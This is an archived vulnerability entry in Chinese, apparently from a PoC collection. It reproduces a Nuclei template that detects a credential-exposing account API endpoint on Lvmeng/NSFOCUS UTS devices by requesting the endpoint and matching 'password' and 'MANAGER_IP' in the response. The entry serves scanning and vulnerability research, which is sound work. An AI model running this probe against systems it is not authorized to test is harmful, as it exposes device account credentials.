---
title: 'lvmeng-uts-disclosure: Lvmeng - UTS Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Lvmeng
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/lvmeng-uts-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/84-J0Hv3uNWv3-h6fBYb2q7Az0rjkZE1pYWdXA1QQLMo6u6S5k5G1JPS-fZZg-nnnLl11osHGmOSqLI
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/lvmeng-uts-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.0.8
- https://github.com/GhostTroops/scan4all/issues/178
- https://github.com/GhostTroops/scan4all/issues/171
- https://github.com/Elsfa7-110/kenzer-templates
---

# lvmeng-uts-disclosure: Lvmeng - UTS Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/84-J0Hv3uNWv3-h6fBYb2q7Az0rjkZE1pYWdXA1QQLMo6u6S5k5G1JPS-fZZg-nnnLl11osHGmOSqLI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Lvmeng
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Lvmeng UTS was discovered.

## PoC

```yaml
id: lvmeng-uts-disclosure

info:
  name: Lvmeng - UTS Disclosure
  author: pikpikcu
  severity: high
  description: Lvmeng UTS was discovered.
  metadata:
    max-request: 1
  tags: config,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/webapi/v1/system/accountmanage/account"

    headers:
      Content-Type: application/json

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "application/json"
        condition: and
        part: header

      - type: word
        words:
          - "password"
          - "nsfocus_uts"
          - "MANAGER_IP"
        condition: and
        part: body
# digest: 4b0a00483046022100fafda5db26f85db61820d9002c0b91f5ac6abe85f66d91db0a2bfd189c8db912022100d80c12021a00d3330e56003552935a5cf14280cf2e9c115bc8697b9d425254c3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_lvmeng-uts-disclosure-lvmeng-uts-disclosure.yaml`](../../pocs/2025/2025_lvmeng-uts-disclosure-lvmeng-uts-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/lvmeng-uts-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.0.8
- https://github.com/GhostTroops/scan4all/issues/178
- https://github.com/GhostTroops/scan4all/issues/171
- https://github.com/Elsfa7-110/kenzer-templates
